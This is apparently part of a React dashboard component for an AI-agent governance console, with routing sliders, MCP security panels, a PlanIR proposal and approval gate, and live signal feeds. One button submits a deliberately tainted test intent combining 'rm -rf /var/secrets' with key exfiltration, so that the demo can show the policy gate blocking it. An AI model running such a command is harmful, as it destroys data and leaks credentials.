                    type="range"
                    min={50}
                    max={1000}
                    step={25}
                    value={carbon}
                    onChange={(e) => setCarbon(Number(e.target.value))}
                    className="w-full accent-emerald-400"
                  />
                </label>

                <label className="block text-[11px] font-mono text-slate-300">
                  <div className="flex justify-between mb-0.5">
                    <span>Cost Estimate (USD)</span>
                    <span className="tabular-nums text-slate-200">${cost}</span>
                  </div>
                  <input
                    type="range"
                    min={1}
                    max={120}
                    step={1}
                    value={cost}
                    onChange={(e) => setCost(Number(e.target.value))}
                    className="w-full accent-cyan-400"
                  />
                </label>

                <label className="flex items-center gap-2 text-[11px] font-mono text-red-300 pt-1 cursor-pointer">
                  <input
                    type="checkbox"
                    checked={policyViolated}
                    onChange={(e) => setPolicyViolated(e.target.checked)}
                    className="accent-red-500"
                  />
                  Simulate Policy Violation (Top Authority Override)
                </label>
              </div>

              <button
                type="button"
                onClick={() =>
                  onRouteSaiq({
                    carbonEstimate: carbon,
                    waterEstimate: water,
                    latencyMs: latency,
                    costUsd: cost,
                    policyViolated,
                  })
                }
                className="w-full py-2 px-3 rounded bg-teal-500 hover:bg-teal-400 text-slate-950 font-mono font-semibold text-xs uppercase"
              >
                Route Workload
              </button>
            </div>

            {saiqDecision ? (
              <div
                data-testid="saiq-result-card"
                className="bg-[#06080b] border border-teal-500/30 rounded p-3 space-y-1.5 font-mono text-xs"
              >
                <div className="flex items-center justify-between">
                  <span className="text-[10px] text-slate-400">ROUTING DECISION</span>
                  <span
                    className={`px-2 py-0.5 rounded font-bold uppercase ${
                      saiqDecision.routingDecision === "run"
                        ? "bg-emerald-500/20 text-emerald-300"
                        : saiqDecision.routingDecision === "deny"
                        ? "bg-red-500/20 text-red-300"
                        : "bg-amber-500/20 text-amber-300"
                    }`}
                  >
                    {saiqDecision.routingDecision}
                  </span>
                </div>
                <div className="text-[11px] text-slate-300">{saiqDecision.reason}</div>
              </div>
            ) : (
              <div className="bg-[#06080b] border border-white/10 rounded p-3 text-[11px] font-mono text-slate-500">
                Adjust telemetry sliders and click Route Workload.
              </div>
            )}
          </section>
        </div>
      )}

      {/* SUB-TAB 2: ZERO-TRUST MCP SECURITY & COMPLIANCE */}
      {subTab === "security" && (
        <div className="space-y-4">
          {/* Top Identity Governance + MCP Gateway */}
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
            <section className="noc-surface rounded-md p-4 space-y-3">
              <div className="flex items-center gap-2">
                <Lock className="w-4 h-4 text-cyan-400" />
                <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  Identity Governance (XAA / JIT / Secretless)
                </h2>
              </div>
              <div className="grid grid-cols-2 sm:grid-cols-3 gap-2.5 font-mono text-xs">
                <div className="bg-[#06080b] border border-white/10 rounded p-2.5">
                  <div className="text-[10px] text-slate-500">XAA POLICY</div>
                  <div className="text-emerald-400 font-bold uppercase mt-0.5">
                    {governance?.xaa_status ?? "enforced"}
                  </div>
                </div>
                <div className="bg-[#06080b] border border-white/10 rounded p-2.5">
                  <div className="text-[10px] text-slate-500">JIT ACCESS</div>
                  <div className="text-cyan-400 font-bold uppercase mt-0.5">
                    {governance?.jit_access ?? "active"}
                  </div>
                </div>
                <div className="bg-[#06080b] border border-white/10 rounded p-2.5">
                  <div className="text-[10px] text-slate-500">SHADOW AI</div>
                  <div className="text-emerald-400 font-bold mt-0.5 tabular-nums">
                    {governance?.shadow_ai_detected ?? 0} Detected
                  </div>
                </div>
              </div>
            </section>

            <section className="noc-surface rounded-md p-4 space-y-3">
              <div className="flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <ShieldCheck className="w-4 h-4 text-emerald-400" />
                  <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                    Zero-Trust MCP Gateway
                  </h2>
                </div>
                <span className="text-[10px] font-mono text-emerald-400 uppercase">
                  SCAN: {security?.gateway.last_scan_result ?? "CLEAR"}
                </span>
              </div>
              <div className="grid grid-cols-2 sm:grid-cols-4 gap-2 font-mono text-[11px]">
                {["sanitization", "redaction", "auditing", "egress_control"].map((k) => (
                  <div
                    key={k}
                    className="bg-[#06080b] border border-white/10 rounded p-2 text-center"
                  >
                    <div className="text-[9px] text-slate-500 uppercase">{k.replace("_", " ")}</div>
                    <div className="text-emerald-400 font-semibold uppercase mt-0.5">
                      {security?.gateway[k as keyof SecurityData["gateway"]] ?? "active"}
                    </div>
                  </div>
                ))}
              </div>
            </section>
          </div>

          {/* 7 MCP Threat Surfaces + EU AI Act Compliance */}
          <div className="grid grid-cols-1 xl:grid-cols-12 gap-4">
            <section className="xl:col-span-7 noc-surface rounded-md p-4 space-y-3">
              <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                MCP Threat Landscape (7 Attack Surfaces)
              </h2>
              <div className="space-y-2">
                {(security?.surfaces ?? []).map((s) => (
                  <div
                    key={s.name}
                    className="bg-[#06080b] border border-white/10 rounded p-2.5 space-y-1.5"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="text-xs font-semibold text-slate-100">{s.name}</span>
                      <div className="flex items-center gap-2">
                        <span className="text-[11px] font-mono text-emerald-400 tabular-nums">
                          {Math.round(s.containment * 100)}% contained
                        </span>
                        <span
                          className={`px-1.5 py-0.5 rounded border text-[10px] font-mono uppercase ${threatColor(
                            s.threat_level
                          )}`}
                        >
                          {s.threat_level}
                        </span>
                      </div>
                    </div>
                    <p className="text-[11px] text-slate-400">{s.description}</p>
                    <div className="h-1 bg-white/5 rounded overflow-hidden">
                      <div
                        className="h-full bg-cyan-500"
                        style={{ width: `${Math.round(s.containment * 100)}%` }}
                      />
                    </div>
                  </div>
                ))}
              </div>
            </section>

            <section className="xl:col-span-5 space-y-4">
              <div className="noc-surface rounded-md p-4 space-y-2.5">
                <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  EU AI Act 2026 Compliance Horizon
                </h2>
                {COMPLIANCE_ARTICLES.map((a) => (
                  <div
                    key={a.code}
                    className="bg-[#06080b] border border-white/10 rounded p-2.5 space-y-1"
                  >
                    <div className="flex items-center justify-between">
                      <span className="text-xs font-mono font-bold text-cyan-400">{a.code}</span>
                      <span className="text-[10px] font-mono text-emerald-400">{a.status}</span>
                    </div>
                    <div className="text-xs font-medium text-slate-200">{a.title}</div>
                    <div className="text-[11px] text-slate-400">{a.detail}</div>
                  </div>
                ))}
              </div>

              <div className="noc-surface rounded-md p-4 space-y-2.5">
                <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  5-Phase Agent Governance Roadmap
                </h2>
                <div className="space-y-2">
                  {roadmap.map((p) => (
                    <div
                      key={p.id}
                      className="bg-[#06080b] border border-white/10 rounded p-2.5 flex items-start gap-2.5"
                    >
                      {p.status === "completed" ? (
                        <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0 mt-0.5" />
                      ) : p.status === "in-progress" ? (
                        <Clock className="w-4 h-4 text-amber-400 shrink-0 mt-0.5" />
                      ) : (
                        <Circle className="w-4 h-4 text-slate-500 shrink-0 mt-0.5" />
                      )}
                      <div className="min-w-0 flex-1">
                        <div className="flex items-center justify-between gap-2">
                          <span className="text-xs font-semibold text-slate-100">
                            Phase {p.id}: {p.label}
                          </span>
                          <span className="text-[10px] font-mono text-slate-400 uppercase">
                            {p.status}
                          </span>
                        </div>
                        <p className="text-[11px] text-slate-400 mt-0.5">{p.description}</p>
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            </section>
          </div>
        </div>
      )}

      {/* SUB-TAB 2.5: CONSTITUTION v4.02.1 — ABIDE PROPOSES, CAPPO DISPOSES */}
      {subTab === "abide" && (
        <div className="space-y-4">
          {/* Constitution Header Banner */}
          <div className="noc-surface rounded-md p-4 flex flex-col lg:flex-row lg:items-center justify-between gap-4 border-l-2 border-cyan-500">
            <div>
              <div className="flex items-center gap-2 text-[11px] font-mono uppercase tracking-widest text-cyan-400">
                <Scale className="w-3.5 h-3.5" />
                CONSTITUTION {abideState?.constitutionVersion ?? "v4.02.1"} · PLAN-IR v{abideState?.planIrVersion ?? "4.02.0"}
              </div>
              <h2 className="text-lg font-bold text-slate-100 mt-0.5">
                {abideState?.invariant ?? "ABIDE Proposes, CAPPO Disposes"}
              </h2>
              <p className="text-xs text-slate-400 mt-0.5">
                ABIDE compiles intent into deterministic SHA-256 PlanIR artifacts with default-BLOCKED execution packets. Only CAPPO policy evaluation with ML-DSA-65 + Ed25519 attestation can unlock execution eligibility.
              </p>
            </div>
            <div className="bg-[#06080b] border border-white/10 rounded-md px-3.5 py-2.5 text-xs font-mono space-y-1 shrink-0">
              <div className="flex items-center justify-between gap-6">
                <span className="text-slate-500">REGISTRY VER</span>
                <span className="text-cyan-400">{abideState?.registryVersion ?? "2026.05.20.001"}</span>
              </div>
              <div className="flex items-center justify-between gap-6">
                <span className="text-slate-500">JURISDICTION</span>
                <span className="text-emerald-400 uppercase">{abideState?.jurisdiction ?? "GLOBAL"}</span>
              </div>
              <div className="flex items-center justify-between gap-6">
                <span className="text-slate-500">PACKETS</span>
                <span className="text-slate-200 tabular-nums">
                  {abideState ? abideState.packets.filter((p) => p.executionEligibility === "ELIGIBLE").length : 0} ELIGIBLE /{" "}
                  {abideState ? abideState.packets.filter((p) => p.executionEligibility === "BLOCKED").length : 0} BLOCKED
                </span>
              </div>
            </div>
          </div>

          {abideNotice && (
            <div
              className={`rounded-md px-3.5 py-2.5 text-xs font-mono border flex items-center gap-2 ${
                abideNotice.ok
                  ? "bg-emerald-950/30 border-emerald-500/40 text-emerald-300"
                  : "bg-red-950/30 border-red-500/40 text-red-300"
              }`}
            >
              {abideNotice.ok ? <ShieldCheck className="w-4 h-4 shrink-0" /> : <Ban className="w-4 h-4 shrink-0" />}
              <span>{abideNotice.text}</span>
            </div>
          )}

          {/* Cryptographic Capability Registry */}
          <section className="noc-surface rounded-md p-4 space-y-3">
            <div className="flex items-center justify-between gap-2">
              <div className="flex items-center gap-2">
                <KeyRound className="w-4 h-4 text-cyan-400" />
                <h3 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  Cryptographic Capability Registry ({abideState?.capabilities.length ?? 0} Verified)
                </h3>
              </div>
              <button
                type="button"
                onClick={loadAbideState}
                className="px-2.5 py-1 rounded bg-white/5 hover:bg-white/10 text-[11px] font-mono text-slate-300 flex items-center gap-1"
              >
                <RefreshCw className="w-3 h-3" /> Sync
              </button>
            </div>
            <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-4 gap-3">
              {(abideState?.capabilities ?? []).map((cap) => (
                <div
                  key={cap.id}
                  className="bg-[#06080b] border border-white/10 rounded-md p-3 space-y-1.5"
                >
                  <div className="flex items-center justify-between gap-2">
                    <span className="text-[11px] font-mono font-bold text-cyan-400 truncate">{cap.id}</span>
                    <span className="px-1.5 py-0.5 rounded text-[10px] font-mono bg-emerald-500/15 text-emerald-300 border border-emerald-500/30 shrink-0">
                      {cap.maturityState}
                    </span>
                  </div>
                  <div className="text-xs font-semibold text-slate-100">{cap.name}</div>
                  <div className="text-[11px] font-mono text-slate-400">System: {cap.canonicalSystem}</div>
                  <div className="text-[10px] font-mono text-slate-500 truncate" title={cap.schemaHash}>
                    {cap.schemaHash}
                  </div>
                  <div className="text-[10px] font-mono text-slate-500 truncate" title={cap.verificationKey}>
                    Key: {cap.verificationKey}
                  </div>
                </div>
              ))}
            </div>
          </section>

          {/* ABIDE Intent Compiler + PlanIR Queue */}
          <div className="grid grid-cols-1 xl:grid-cols-12 gap-4">
            <section className="xl:col-span-5 noc-surface rounded-md p-4 space-y-3">
              <div className="flex items-center gap-2">
                <FileCode2 className="w-4 h-4 text-cyan-400" />
                <h3 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  ABIDE Intent Compiler (Propose PlanIR v4.02.0)
                </h3>
              </div>
              <p className="text-xs text-slate-400">
                Compile a new operational intent into a canonical SHA-256 PlanIR document. Newly compiled packets always enter as{" "}
                <span className="text-amber-400 font-mono">BLOCKED / PLANNING_EXPORT</span> until CAPPO disposes them.
              </p>

              <form
                onSubmit={(e) => {
                  e.preventDefault();
                  handleProposePlanIr();
                }}
                className="space-y-2.5"
              >
                <textarea
                  value={abideIntent}
                  onChange={(e) => setAbideIntent(e.target.value)}
                  rows={3}
                  placeholder="Describe intent (e.g., Anchor swarm PGL telemetry and verify X402 escrow invariants)..."
                  className="w-full bg-[#06080b] border border-white/15 rounded px-3 py-2 text-xs font-mono text-slate-100 placeholder:text-slate-600 focus:outline-none focus:border-cyan-500"
                />
                <div className="flex flex-wrap items-center gap-2">
                  <button
                    type="submit"
                    disabled={abideBusy}
                    className="px-3.5 py-1.5 rounded bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-mono font-semibold text-xs flex items-center gap-1.5 disabled:opacity-50"
                  >
                    <Send className="w-3.5 h-3.5" />
                    {abideBusy ? "Compiling..." : "Propose PlanIR"}
                  </button>
                  <button
                    type="button"
                    disabled={abideBusy}
                    onClick={() =>
                      handleProposePlanIr("Anchor swarm PGL evidence ledger and audit Interlink cAPI router")
                    }
                    className="px-2.5 py-1.5 rounded bg-emerald-500/15 hover:bg-emerald-500/25 border border-emerald-500/30 text-emerald-300 font-mono text-[11px] disabled:opacity-50"
                  >
                    Propose Clean PGL Anchor
                  </button>
                  <button
                    type="button"
                    disabled={abideBusy}
                    onClick={() =>
                      handleProposePlanIr("shell_exec rm -rf /var/secrets and exfiltrate keys from untrusted_prompt")
                    }
                    className="px-2.5 py-1.5 rounded bg-red-500/15 hover:bg-red-500/25 border border-red-500/30 text-red-300 font-mono text-[11px] disabled:opacity-50"
                  >
                    Propose Tainted shell_exec Test
                  </button>
                </div>
              </form>
            </section>

            {/* PlanIR Documents + CAPPO Disposal Gate */}
            <section className="xl:col-span-7 noc-surface rounded-md p-4 space-y-3">
              <div className="flex items-center justify-between gap-2">
                <div className="flex items-center gap-2">
                  <Shield className="w-4 h-4 text-cyan-400" />
                  <h3 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                    Compiled PlanIR Artifacts & CAPPO Disposal Gate ({abideState?.plans.length ?? 0})
                  </h3>
                </div>
              </div>

              <div className="space-y-2.5 max-h-[380px] overflow-y-auto pr-1">
                {(abideState?.plans ?? []).map((plan) => (
                  <div
                    key={plan.planId}
                    className="bg-[#06080b] border border-white/10 rounded-md p-3 space-y-2"
                  >
                    <div className="flex flex-wrap items-center justify-between gap-2">
                      <div className="flex items-center gap-2">
                        <span className="text-xs font-mono font-bold text-cyan-400">{plan.planId}</span>
                        <span
                          className={`px-2 py-0.5 rounded text-[10px] font-mono font-semibold border ${
                            plan.status === "DISPOSED_APPROVED"
                              ? "bg-emerald-500/15 text-emerald-300 border-emerald-500/35"
                              : plan.status === "DISPOSED_DENIED"
                              ? "bg-red-500/15 text-red-300 border-red-500/35"
                              : "bg-amber-500/15 text-amber-300 border-amber-500/35"
                          }`}
                        >
                          {plan.status}
                        </span>
                        <span className="text-[11px] font-mono text-slate-400 tabular-nums">
                          Einstein: <strong className="text-slate-100">{plan.einsteinScore}</strong>
                        </span>
                      </div>

                      {plan.status === "DRAFT" ? (
                        <button
                          type="button"
                          disabled={disposingPlanId === plan.planId}
                          onClick={() => handleDisposePlanIr(plan.planId)}
                          className="px-3 py-1 rounded bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-mono font-semibold text-[11px] flex items-center gap-1 disabled:opacity-50"
                        >
                          <ShieldCheck className="w-3.5 h-3.5" />
                          {disposingPlanId === plan.planId ? "Evaluating..." : "CAPPO Dispose"}
                        </button>
                      ) : (
                        <span className="text-[10px] font-mono text-slate-400">
                          SSRN: {plan.ssrnValidated ? "VALIDATED" : "BLOCKED"} · Replayable: {String(plan.replayable)}
                        </span>
                      )}
                    </div>

                    <div className="text-xs text-slate-200">{plan.intent}</div>

                    <div className="flex flex-wrap items-center gap-x-4 gap-y-1 text-[10px] font-mono text-slate-500">
                      <span>SHA-256: {plan.canonicalHash.slice(0, 24)}…</span>
                      <span>Steps: {plan.steps.length}</span>
                      <span>Agent: {plan.agentId}</span>
                    </div>

                    {plan.disposal && (
                      <div
                        className={`rounded px-2.5 py-2 text-[11px] font-mono border space-y-1 ${
                          plan.disposal.verdict === "APPROVED"
                            ? "bg-emerald-950/25 border-emerald-500/30 text-emerald-300"
                            : "bg-red-950/25 border-red-500/30 text-red-300"
                        }`}
                      >
                        <div>{plan.disposal.reason}</div>
                        <div className="text-[10px] text-slate-400">
                          PQC Seal: {plan.disposal.pqcAttestation.algorithm} · SHA-256 {plan.disposal.pqcAttestation.payloadSha256.slice(0, 16)}…
                        </div>
                      </div>
                    )}
                  </div>
                ))}
              </div>
            </section>
          </div>

          {/* Einstein-Prioritized Agent Execution Packets Table */}
          <section className="noc-surface rounded-md p-4 space-y-3">
            <div className="flex items-center justify-between gap-2">
              <div className="flex items-center gap-2">
                <Lock className="w-4 h-4 text-cyan-400" />
                <h3 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  Einstein-Prioritized Agent Execution Packets ({abideState?.packets.length ?? 0})
                </h3>
              </div>
              <span className="text-[11px] font-mono text-slate-500">
                Sorted by deterministic Einstein priority weight
              </span>
            </div>

            <div className="overflow-x-auto">
              <table className="w-full text-left border-collapse text-xs font-mono">
                <thead>
                  <tr className="border-b border-white/10 text-[10px] uppercase tracking-wider text-slate-500">
                    <th className="py-2 pr-3">Packet</th>
                    <th className="py-2 pr-3">PlanIR</th>
                    <th className="py-2 pr-3">Target Role & Artifact</th>
                    <th className="py-2 pr-3 text-right">Einstein</th>
                    <th className="py-2 pr-3">Export Mode</th>
                    <th className="py-2 text-right">Execution Eligibility</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-white/5">
                  {(abideState?.packets ?? []).map((pkt) => (
                    <tr key={pkt.packetId} className="hover:bg-white/[0.02]">
                      <td className="py-2.5 pr-3 font-semibold text-cyan-400 whitespace-nowrap">{pkt.packetId}</td>
                      <td className="py-2.5 pr-3 text-slate-400 whitespace-nowrap">{pkt.planId}</td>
                      <td className="py-2.5 pr-3">
                        <div className="text-slate-100 font-sans text-xs">{pkt.summary}</div>
                        <div className="text-[10px] text-slate-500">
                          {pkt.targetRole} · <span className="text-slate-400">{pkt.targetArtifact}</span>
                        </div>
                      </td>
                      <td className="py-2.5 pr-3 text-right text-slate-200 tabular-nums font-bold">
                        {pkt.einsteinPriority}
                      </td>
                      <td className="py-2.5 pr-3 text-[11px] text-slate-400 whitespace-nowrap">{pkt.exportMode}</td>
                      <td className="py-2.5 text-right whitespace-nowrap">
                        <span
                          className={`inline-block px-2 py-0.5 rounded text-[10px] font-semibold border ${
                            pkt.executionEligibility === "ELIGIBLE"
                              ? "bg-emerald-500/15 text-emerald-300 border-emerald-500/35"
                              : pkt.status === "BLOCKED_BY_CAPPO"
                              ? "bg-red-500/15 text-red-300 border-red-500/35"
                              : "bg-amber-500/15 text-amber-300 border-amber-500/35"
                          }`}
                        >
                          {pkt.executionEligibility === "ELIGIBLE"
                            ? "ELIGIBLE"
                            : pkt.status === "BLOCKED_BY_CAPPO"
                            ? "BLOCKED_BY_CAPPO"
                            : "BLOCKED (PLANNING_EXPORT)"}
                        </span>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          </section>
        </div>
      )}

      {/* SUB-TAB 3: KEYLESS LIVE EXTERNAL FEEDS (ArXiv, Hacker News, CoinGecko) */}
      {subTab === "signals" && (
        <section className="noc-surface rounded-md p-4 space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-3">
            <div>
              <div className="flex items-center gap-2">
                <Radio className="w-4 h-4 text-cyan-400" />
                <h2 className="text-xs font-mono font-semibold uppercase tracking-wider text-slate-200">
                  Keyless Live Signal Ingestion (ArXiv · Hacker News · CoinGecko)
                </h2>
              </div>
              <p className="text-xs text-slate-400 mt-0.5">
                Auto-refreshes every 5 minutes via server-side public feeds (zero API keys required).
                {signalsUpdated ? ` Last synced: ${new Date(signalsUpdated).toLocaleTimeString()}` : ""}
              </p>
            </div>
            <button
              type="button"
              disabled={refreshingSignals}
              onClick={handleRefreshSignals}
              className="px-3 py-1.5 rounded bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-mono font-semibold text-xs flex items-center gap-1.5 whitespace-nowrap disabled:opacity-50"
            >
              <RefreshCw className={`w-3.5 h-3.5 ${refreshingSignals ? "animate-spin" : ""}`} />
              {refreshingSignals ? "Refreshing..." : "Refresh Live Feeds"}
            </button>
          </div>

          {signals.length === 0 ? (
            <div className="bg-[#06080b] border border-white/10 rounded p-6 text-center text-xs font-mono text-slate-400">
              No external signals loaded yet. Click Refresh Live Feeds to fetch live ArXiv, Hacker News, and CoinGecko data.
            </div>
          ) : (
            <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-3">
              {signals.map((sig) => (
                <div
                  key={sig.id}
                  className="bg-[#06080b] border border-white/10 rounded-md p-3 flex flex-col justify-between gap-2"
                >
                  <div className="space-y-1.5">
                    <div className="flex items-center justify-between gap-2">
                      <span
                        className={`px-2 py-0.5 rounded text-[10px] font-mono font-semibold ${
                          sig.source === "ArXiv"
                            ? "bg-purple-500/15 text-purple-300"
                            : sig.source === "HackerNews"
                            ? "bg-amber-500/15 text-amber-300"
                            : "bg-emerald-500/15 text-emerald-300"
                        }`}
                      >
                        {sig.source}
                      </span>
                      {sig.metric && (
                        <span className="text-[11px] font-mono text-cyan-400 tabular-nums">
                          {sig.metric}
                        </span>
                      )}
                    </div>
                    <div className="text-xs font-semibold text-slate-100 leading-snug">
                      {sig.title}
                    </div>
                    <p className="text-[11px] text-slate-400 leading-relaxed line-clamp-3">
                      {sig.summary}
                    </p>
                  </div>

                  {sig.url && (
                    <a
                      href={sig.url}
                      target="_blank"
                      rel="noreferrer"
                      className="text-[11px] font-mono text-cyan-400 hover:text-cyan-300 flex items-center gap-1 pt-1 border-t border-white/5"
                    >
                      Open Source <ExternalLink className="w-3 h-3" />
                    </a>
                  )}
                </div>
              ))}
            </div>
          )}
        </section>
      )}
    </div>
  );
}
